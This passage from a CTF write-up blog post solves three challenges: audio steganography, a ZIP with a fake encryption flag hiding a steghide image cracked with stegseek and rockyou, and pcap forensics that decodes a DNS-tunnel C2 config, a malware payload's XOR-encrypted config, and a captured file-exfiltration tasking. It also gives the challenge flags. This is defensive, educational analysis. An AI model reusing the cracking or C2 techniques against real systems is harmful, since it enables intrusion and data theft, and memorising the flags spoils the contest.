size=int.from_bytes(p[24:28],'big')
msg=p[32:32+size].decode('utf-8','replace')
print(size,repr(p[:size+28]))
print(size,msg)
EOF
48 b'DSSFflag.txt\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x000\x00\x00\x00flag\xe6\x98\xaf\xe2\x80\x9c\xe6\x88\x91\xe7\x88\xb1\xe5\x90\xac\xe9\x9f\xb3\xe4\xb9\x90\xe2\x80\x9d\xe7\x9a\x84MD5\xef\xbc\x8832\xef\xbc\x89\xe5\xb0'
48 flag是“我爱听音乐”的MD5（32）小写
```

完整解脚本从 WAV 提取低半字节，校验头部 SHA1，解出提示文本并打印 flag。

```python
import wave, hashlib, re
from Crypto.Cipher import AES

w = wave.open('/tmp/unpacked/music/sound.wav', 'rb')
data = w.readframes(w.getnframes())
s = [int.from_bytes(data[i:i+2], 'little') for i in range(0, len(data), 2)]
low = bytes(((s[2*i] & 15) << 4) | (s[2*i+1] & 15) for i in range(len(s) // 2))
key = b'zxcv'.ljust(32, b'\0')
assert low[:4] == b'DSCF'
assert hashlib.sha1(key).hexdigest() == low[6:26].hex()
plain = AES.new(key, AES.MODE_ECB).decrypt(low[26:122])
size = int.from_bytes(plain[24:28], 'big')
msg = plain[28:28+size].decode('utf-8', 'replace')
phrase = re.search(r'“([^”]+)”', msg).group(1)
print('flag{' + hashlib.md5(phrase.encode()).hexdigest() + '}')
```

用已登录会话提交时，裸 MD5 返回 ​`incorrect`​，包上 ​`flag{}`​ 后返回 ​`Correct`。

```text
'93b7d7f8067156979c7514741e6cc8ec' 200 {"success": true, "data": {"status": "incorrect", "message": "flag错误，请仔细检查后提交。"}}
'flag{93b7d7f8067156979c7514741e6cc8ec}' 200 {"success": true, "data": {"status": "correct", "message": "Correct"}}
```

flag{93b7d7f8067156979c7514741e6cc8ec}

### 国庆快乐

把 zip 当 ZIP 打开，里面只有一个条目 国庆快乐/secret.jpg。zipinfo -v 给出 CRC 0x5047bd99、压缩大小 693114、原始大小 697731，同时 file security status 写着 encrypted；先把这个状态当作疑点，继续看 ZIP 头部。

```shell
$ zipinfo -v /tmp/guoqing_zip 2>/dev/null | grep -A45 -B5 'secret.jpg' | head -100
Central directory entry #2:
  国庆快乐/secret.jpg
  compression method:                             deflated
  file security status:                           encrypted
  32-bit CRC value (hex):                         5047bd99
  compressed size:                                693114 bytes
  uncompressed size:                              697731 bytes
```

脚本把两个本地文件头列了出来。第一个 LFH 在 0，是空目录；第二个 LFH 在 61，flag 为 0x0，comp 为 8，CRC 仍是 0x5047bd99。CDH 那边由 zipinfo 报 encrypted，这个差异说明加密位落在中央目录里，本地文件头和数据段没有按加密写。

```shell
$ python3 - <<'PY'
import struct
raw = open('/tmp/guoqing_zip','rb').read()
p = 0
while True:
    p = raw.find(b'PK\x03\x04', p)
    if p < 0: break
    (ver, flag, comp, tm, dt, crc, cs, us, nl, el) = struct.unpack_from('<HHHHHIIIHH', raw, p+4)
    name = raw[p+30:p+30+nl]
    print('off', p, 'flag', hex(flag), 'comp', comp, 'crc', hex(crc), 'cs', cs, 'us', us, 'nl', nl, 'el', el, 'name', name)
    p += 4
PY
off 0 flag 0x0 comp 0 crc 0x0 cs 0 us 0 nl 9 el 22 name b'\xb9\xfa\xc7\xec\xbf\xec\xc0\xd6/'
off 61 flag 0x0 comp 8 crc 0x5047bd99 cs 693114 us 697731 nl 19 el 32 name b'\xb9\xfa\xc7\xec\xbf\xec\xc0\xd6/secret.jpg'
```

第二个 LFH 的名字 19 字节，extra 32 字节，数据起点就是 61+30+19+32=142。直接从 142 取 693114 字节按 raw deflate 解压，得到 697731 字节，CRC 与头部一致，SHA256 也落定。bkcrack 方向试过不通，原因是数据段本来就是 raw deflate，中央目录的加密标志和本地头部不一致。

```shell
$ python3 - <<'PY'
import struct, zlib, hashlib
raw = open('guoqing_zip','rb').read()
p = raw.find(b'PK\x03\x04', 4)
name_len, extra_len = struct.unpack_from('<HH', raw, p+26)
start = p + 30 + name_len + extra_len
cs = struct.unpack_from('<I', raw, p+18)[0]
payload = raw[start:start+cs]
print('start',start,'cs',cs,'first',payload[:4].hex())
img = zlib.decompress(payload, -15)
print('len',len(img),'crc',hex(zlib.crc32(img)),'sha256',hashlib.sha256(img).hexdigest())
PY
start 142 cs 693114 first b4fc7754
len 697731 crc 0x5047bd99 sha256 54a09318857f1af27041ccd646ab5fa54135b6ec9dc1c6ca2fa10d38f96cb93f
```

解压出来的 secret.jpg 用 file 看是 JPEG 884x1848，注释是 steghide。注释直接给出隐藏工具，下一步不再猜加密方式，直接对 JPEG 跑 stegseek。

```shell
$ file /tmp/secret.jpg
/tmp/secret.jpg: JPEG image data, JFIF standard 1.01, aspect ratio, density 1x1, segment length 16, comment: "steghide", baseline, precision 8, 884x1848, components 3
```

stegseek 用 rockyou 跑这个 JPEG，命中 passphrase 1001，原文件名 coded.txt，内容写到 out_final/out.txt。cat 出来的内容就是 flag。

```shell
$ mkdir -p out_final
$ stegseek secret.jpg /usr/share/wordlists/rockyou.txt out_final/out.txt 2>&1 | tail -20
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "1001"
[i] Original filename: "coded.txt".
[i] Extracting to "out_final/out.txt".
$ cat out_final/out.txt
flag{zxcvbnmlkjhgfdsa}
```

再用 steghide 手动给同一口令，提取结果一致，确认不是 stegseek 的中间输出造成的误读。

```shell
$ steghide extract -sf secret.jpg -p 1001 -xf /tmp/verify_flag.txt -f 2>&1 && cat /tmp/verify_flag.txt
wrote extracted data to "/tmp/verify_flag.txt".
flag{zxcvbnmlkjhgfdsa}
```

把解压和 stegseek 串起来就是下面这个脚本，读 /tmp/guoqing_zip 后只打印 flag。

```python
import binascii
import struct
import subprocess
import tempfile
import zlib
from pathlib import Path

src = Path('/tmp/guoqing_zip')
raw = src.read_bytes()
lfh = raw.find(b'PK\x03\x04', 4)
crc, comp_size, unpacked = struct.unpack_from('<III', raw, lfh + 14)
name_len, extra_len = struct.unpack_from('<HH', raw, lfh + 26)
start = lfh + 30 + name_len + extra_len
data = raw[start:start + comp_size]
img = zlib.decompress(data, -15)
assert len(img) == unpacked and binascii.crc32(img) & 0xffffffff == crc
with tempfile.TemporaryDirectory() as tmp:
    jpg = Path(tmp) / 'secret.jpg'
    out = Path(tmp) / 'out.txt'
    jpg.write_bytes(img)
    subprocess.run(['stegseek', str(jpg), '/usr/share/wordlists/rockyou.txt', str(out)], check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    print(out.read_text().strip())
```

flag{zxcvbnmlkjhgfdsa}

### 暗涌

zip 解开后是 ​`暗涌/` 目录，里面四个文件，两份 pcap、一份情报 JSON、一份题目文本。

```shell
$ unzip -l zip
Archive:  zip
  Length      Date    Time    Name
---------  ---------- -----   ----
        0  2026-11-22 20:00   暗涌/
    13626  2026-10-16 20:57   暗涌/night_traffic.pcap
     1540  2026-11-22 19:41   暗涌/night_traffic_part2.pcap
     3064  2026-10-16 20:57   暗涌/ti_feed.json
     1718  2026-11-22 19:44   暗涌/暗涌.txt
---------                     -------
    19948                     5 files
```

把 night_traffic.pcap 里的 DNS 全列出来，前面 ​`time.windows.com`​、​`www.baidu.com`​ 这些是正常查询，到 frame 35 冒出五条 TXT，查询名分别是 ​`1.s.dnstun.cdn-edge-apac.net`​ 到 ​`5.s.dnstun.cdn-edge-apac.net`，每条响应带一段长度相近的 base64。

```shell
$ tshark -r 暗涌/night_traffic.pcap -Y dns -T fields -e frame.number -e dns.qry.name -e dns.a -e dns.txt
35	3.s.dnstun.cdn-edge-apac.net
36	3.s.dnstun.cdn-edge-apac.net		wic3luYyI6Ii9hcGkvdjIvc3luYyIsInVhIjoiTW96aWxsYS81LjAgKFdpbmRvd3MgTlQgMTAuM
37	5.s.dnstun.cdn-edge-apac.net
38	5.s.dnstun.cdn-edge-apac.net		NGI0YTFkOWYyZTNjNzA4NjUiLCJjb25mX2VuYyI6ImJhc2U2NCt4b3IiLCJ0dGwiOjMwMH0=
39	1.s.dnstun.cdn-edge-apac.net
40	1.s.dnstun.cdn-edge-apac.net		eyJpZCI6InRyay0wOTEzLWFwYWMiLCJwcm90byI6Imh0dHAiLCJob3N0IjoidXBkYXRlLmFwYWM
41	4.s.dnstun.cdn-edge-apac.net
42	4.s.dnstun.cdn-edge-apac.net		DsgV2luNjQ7IHg2NCkgQXBwbGVXZWJLaXQvNTM3LjM2Iiwia2V5IjoiNmIxZjlkM2EyYzhlNTA3
43	2.s.dnstun.cdn-edge-apac.net
44	2.s.dnstun.cdn-edge-apac.net		tY2RubWV0cmljcy5jb20iLCJwb3J0Ijo4MDgwLCJwYXRoIjoiL3BrZy93dV8yMDI2UTMuZGF0Ii
45	update.apac-cdnmetrics.com
46	update.apac-cdnmetrics.com	198.51.100.77
47	update-cdn-sync.top
48	update-cdn-sync.top	45.147.230.9
```

查询名最前面的 ​`1`​ 到 ​`5`​ 是分片序号。单独解任何一段都出不来 JSON，base64 被切断了。按序号拼起来再解，出来一份配置，​`host`​ 字段就是真正的 C2 域名，里面还带着后面要用的 ​`key`。

```python
import struct, base64, json

def pkts(fn):
    d = open(fn, 'rb').read()
    off = 24
    out = []
    while off + 16 <= len(d):
        ts, tu, incl, orig = struct.unpack('<IIII', d[off:off+16])
        off += 16
        out.append(d[off:off+incl])
        off += incl
    return out

def name(d, o):
    parts = []
    while True:
        l = d[o]
        if l == 0:
            return '.'.join(parts), o + 1
        if l & 0xc0 == 0xc0:
            ptr = ((l & 0x3f) << 8) | d[o+1]
            sub, _ = name(d, ptr)
            parts.append(sub)
            return '.'.join(parts), o + 2
        parts.append(d[o+1:o+1+l].decode('latin1'))
        o += 1 + l

frags = {}
for p in pkts('暗涌/night_traffic.pcap'):
    if p[12:14] != b'\x08\x00':
        continue
    ip = p[14:]
    ihl = (ip[0] & 0xf) * 4
    if ip[9] != 17:
        continue
    dns = ip[ihl:][8:]
    qd, an = struct.unpack('>HH', dns[4:8])
    o = 12
    for _ in range(qd):
        n, o = name(dns, o)
        o += 4
    for _ in range(an):
        n, o = name(dns, o)
        t, cl, ttl, rdl = struct.unpack('>HHIH', dns[o:o+10])
        o += 10
        rd = dns[o:o+rdl]
        o += rdl
        if t == 16 and '.s.dnstun.' in n:
            vals = []
            i = 0
            while i < len(rd):
                l = rd[i]
                vals.append(rd[i+1:i+1+l].decode('latin1'))
                i += 1 + l
            frags[int(n.split('.')[0])] = vals[0]

s = ''.join(frags[i] for i in sorted(frags))
cfg = json.loads(base64.b64decode(s + '=' * (-len(s) % 4)))
print(cfg['host'])
print(cfg['key'])
```

```text
update.apac-cdnmetrics.com
6b1f9d3a2c8e5074b4a1d9f2e3c70865
```

frame 45 把这个域名解到 ​`198.51.100.77`​，frame 52 的 ​`GET /pkg/wu_2026Q3.dat`​ 是从这个地址拿文件。用 tshark 把 HTTP 对象导出来，得到 4211 字节的一个文件，文件头是 ​`MZ`。

```shell
$ tshark -r 暗涌/night_traffic.pcap --export-objects http,/tmp/ex
$ file /tmp/ex/wu_2026Q3.dat
/tmp/ex/wu_2026Q3.dat: MS-DOS executable, MZ for MS-DOS
$ md5sum /tmp/ex/wu_2026Q3.dat
8d9ebd20b9bf6c490be24f0244af6b63  /tmp/ex/wu_2026Q3.dat
```

`##CONFIG##`​ 落在偏移 ​`3867`​，后面跟一段 base64，配置里的 ​`conf_enc`​ 写的是 ​`base64+xor`​，密钥就是上一步的 ​`key`。

```shell
$ grep -aob '##CONFIG##' /tmp/ex/wu_2026Q3.dat
3867:##CONFIG##
```

把标记后面的 base64 解出来，再按 ​`key`​ 循环异或，得到一份 JSON，​`campaign`​ 是 ​`CAMP-7F3A91`。

```python
import base64, json
key = bytes.fromhex('6b1f9d3a2c8e5074b4a1d9f2e3c70865')
d = open('/tmp/ex/wu_2026Q3.dat', 'rb').read()
raw = base64.b64decode(d.split(b'##CONFIG##\n')[1].strip())
dec = bytes(c ^ key[i % len(key)] for i, c in enumerate(raw))
print(json.loads(dec)['campaign'])
```

```text
CAMP-7F3A91
```

ti_feed.json 里 campaign 指向 ​`NightShade`​。备用域名 ​`update-cdn-sync.top`​ 在 frame 48 解析到 ​`45.147.230.9`​，情报库里这条 IP 单独入库，指向 ​`RustBucket`，和 campaign 的家族不是同一个。

```python
import json
feed = json.load(open('暗涌/ti_feed.json'))
for i in feed['indicators']:
    if (i['type'] == 'campaign' and i['value'] == 'CAMP-7F3A91') or (i['type'] == 'ip' and i['value'] == '45.147.230.9'):
        print(i['type'], i['value'], i['family'])
```

```text
campaign CAMP-7F3A91 NightShade
ip 45.147.230.9 RustBucket
```

原始抓包里两次 ​`POST /api/v2/sync`​ 的响应解出来都是 ​`OK|sleep=300|task=none`​。part2.pcap 里同一路径的响应换成了一段新的 base64，解开是一条任务，​`target` 用反斜杠拼出 SMB 路径，最后一段就是要外传的文件名。

```python
import base64, json, re
d = open('暗涌/night_traffic_part2.pcap', 'rb').read()
t = json.loads(base64.b64decode(re.findall(rb'eyJ0YXNr[ -~]*?=', d)[0]))
print(t)
print(t['target'].split('\\')[-1])
```

```text
{'task_id': 'TSK-20261014-11', 'action': 'collect', 'proto': 'smb', 'target': '\\\\FS-01\\design\\HX-9_design.dwg', 'dest': '/upload/9f2c', 'deadline': '2026-10-14T03:00:00+08:00', 'note': 'compress before exfil'}
HX-9_design.dwg
```

五小问的值分别落在 C2 域名、文件 MD5、campaign 家族、IP 家族和任务目标文件名上。

flag{update.apac-cdnmetrics.com}  
flag{8d9ebd20b9bf6c490be24f0244af6b63}  
flag{NightShade}  
flag{RustBucket}  
flag{HX-9_design.dwg}


---

> 作者: [lpppp](/)  
> URL: https://lpppp.xyz/posts/polarctf%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A82026%E7%A7%8B%E5%86%AC%E5%AD%A3%E4%B8%AA%E4%BA%BA%E6%8C%91%E6%88%98%E8%B5%9B/  

